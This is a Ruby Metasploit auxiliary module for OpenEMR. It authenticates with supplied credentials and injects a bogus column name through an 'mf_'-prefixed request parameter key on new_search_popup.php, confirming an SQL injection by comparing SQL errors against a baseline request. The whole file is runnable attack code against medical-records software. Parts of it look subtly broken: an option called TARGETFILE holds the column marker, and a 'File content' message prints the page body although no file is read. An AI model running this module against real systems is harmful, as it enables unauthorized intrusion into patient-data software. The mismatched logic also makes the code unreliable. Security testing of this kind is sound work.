class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Patient Search SQL Injection via Parameter Key',
        'Description' => %q{
          This module exploits an SQL injection vulnerability in OpenEMR prior to 8.0.0.3.
          The interface/new/new_search_popup.php endpoint builds WHERE/relevance clauses
          from request parameter KEYS. A key prefixed with 'mf_' has the prefix stripped
          and the remainder used as a column identifier, concatenated into the query with
          add_escape_custom() which does not escape backticks or validate the column name.
          An authenticated user can inject SQL via the parameter name. This is a confirm-only
          error-based check: a bogus column key produces an 'Unknown column' SQL error on
          vulnerable builds. Patched in 8.0.0.3 with escape_sql_column_name() whitelisting.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-29187']
        ],
        'DisclosureDate' => 'Mar 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [true, 'The password to authenticate with', '']),
        OptString.new('SITE', [true, 'The OpenEMR site name', 'default']),
        OptString.new('TARGETFILE', [true, 'The bogus column name marker to inject', 'amndrXcol'])
      ]
    )
  end

  def run
    cookie = do_login
    unless cookie
      print_error('Authentication failed')
      return
    end
    print_good("Authenticated as #{datastore['USERNAME']}")

    marker = datastore['TARGETFILE']
    endpoint = normalize_uri(target_uri.path, 'interface', 'new', 'new_search_popup.php')

    baseline_res = send_request_cgi(
      'method' => 'GET',
      'uri' => endpoint,
      'cookie' => cookie,
      'vars_get' => {
        'mf_fname' => 'a',
        'site' => datastore['SITE']
      }
    )

    unless baseline_res
      print_error('No response from baseline request')
      return
    end

    injected_res = send_request_cgi(
      'method' => 'GET',
      'uri' => endpoint,
      'cookie' => cookie,
      'vars_get' => {
        "mf_#{marker}" => 'a',
        'site' => datastore['SITE']
      }
    )

    unless injected_res
      print_error('No response from injected request')
      return
    end

    error_markers = ['unknown column', 'sql', 'mysqli', 'syntax']
    baseline_has_error = error_markers.any? { |m| baseline_res.body.to_s.downcase.include?(m) }
    injected_has_error = error_markers.any? { |m| injected_res.body.to_s.downcase.include?(m) }

    print_status("Baseline (mf_fname) SQL error: #{baseline_has_error}")
    print_status("Injected (mf_#{marker}) SQL error: #{injected_has_error}")

    if injected_has_error && !baseline_has_error
      print_good("SQL injection confirmed via parameter key 'mf_#{marker}'")
      print_good('[+] File content:')
      print_line(injected_res.body.to_s)

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "SQL injection via parameter key in new_search_popup.php"
      )
    else
      print_error('SQL injection not confirmed (no differential SQL error)')
    end
  end

  def do_login
    # Seed the PHP session first, then thread its cookie through the login POST.
    seed = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    seed_cookie = seed ? seed.get_cookies : ''

    login_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => login_uri,
      'cookie' => seed_cookie,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    return nil unless res

    if [302, 303].include?(res.code) && res.headers['Location'].to_s.include?('token_main')
      merged = res.get_cookies.to_s.empty? ? seed_cookie : res.get_cookies
      return merged
    end

    if res.get_cookies.to_s.include?('OpenEMR')
      return res.get_cookies
    end

    nil
  end

  def target_uri
    URI.parse(datastore['TARGETURI'])
  end
end